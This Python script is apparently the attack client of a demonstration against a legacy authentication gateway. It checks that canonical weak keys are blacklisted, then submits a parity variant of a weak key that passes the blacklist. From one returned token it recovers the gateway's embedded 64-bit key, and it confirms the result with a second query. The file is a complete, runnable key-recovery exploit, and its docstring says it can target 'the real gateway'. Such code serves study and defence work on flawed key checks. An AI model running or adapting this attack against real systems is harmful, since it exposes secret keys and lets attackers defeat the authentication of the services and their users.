#!/usr/bin/env python3
"""
C5 - attack client (client side of the client-server example).

Connects to the gateway, shows that the four canonical weak keys are refused,
then sends ONE crafted request whose transport key is a parity variant of a
weak key (not on the blacklist). From the single returned token it recovers the
full 64-bit embedded key K1 = token XOR message XOR SID.

Run (against gateway_server.py or the real gateway):
    python attack_client.py --host 127.0.0.1 --port 8080
"""

import argparse
import json
import socket

from legacy_auth import SID, ATTACK_TRANSPORT_KEY, CANONICAL_WEAK_KEYS, recover_k1_from_token, xor


def query(host, port, message_hex, transport_key_hex):
    req = {"op": "authenticate", "message": message_hex, "transport_key": transport_key_hex}
    with socket.create_connection((host, port), timeout=10) as s:
        s.sendall((json.dumps(req) + "\n").encode())
        data = b""
        while b"\n" not in data:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    return json.loads(data.decode().strip())


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--host", default="127.0.0.1")
    p.add_argument("--port", type=int, default=8080)
    p.add_argument("--message", default="0011223344556677")
    args = p.parse_args()

    print("[*] SID (public):", SID.hex(), "=", SID.decode())

    # 1) Show the blacklist is active: a canonical weak key is refused.
    canon = sorted(CANONICAL_WEAK_KEYS)[0]
    r = query(args.host, args.port, args.message, canon)
    print(f"[*] canonical weak key {canon} -> {r.get('error', r)}")

    # 2) The attack: parity variant of that weak key. Cryptographically weak
    #    (E == D) but not literally on the blacklist, so it is accepted.
    k2 = ATTACK_TRANSPORT_KEY.hex()
    r = query(args.host, args.port, args.message, k2)
    if "token" not in r:
        print("[!] gateway did not return a token:", r)
        return 1
    token = bytes.fromhex(r["token"])
    print(f"[*] crafted weak key   {k2} -> token {token.hex()} (accepted)")

    # 3) Recover.
    m = bytes.fromhex(args.message)
    k1 = recover_k1_from_token(token, m)
    print()
    print("[+] K1 = token XOR message XOR SID")
    print(f"[+]    = {token.hex()} XOR {m.hex()} XOR {SID.hex()}")
    print(f"[+] recovered embedded key K1 = {k1.hex()}")

    # 4) Independent confirmation: a second message must yield the same K1.
    m2 = "cafebabedeadbeef"
    r2 = query(args.host, args.port, m2, k2)
    k1b = recover_k1_from_token(bytes.fromhex(r2["token"]), bytes.fromhex(m2))
    print(f"[+] second message {m2} -> same K1: {k1b.hex() == k1.hex()}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
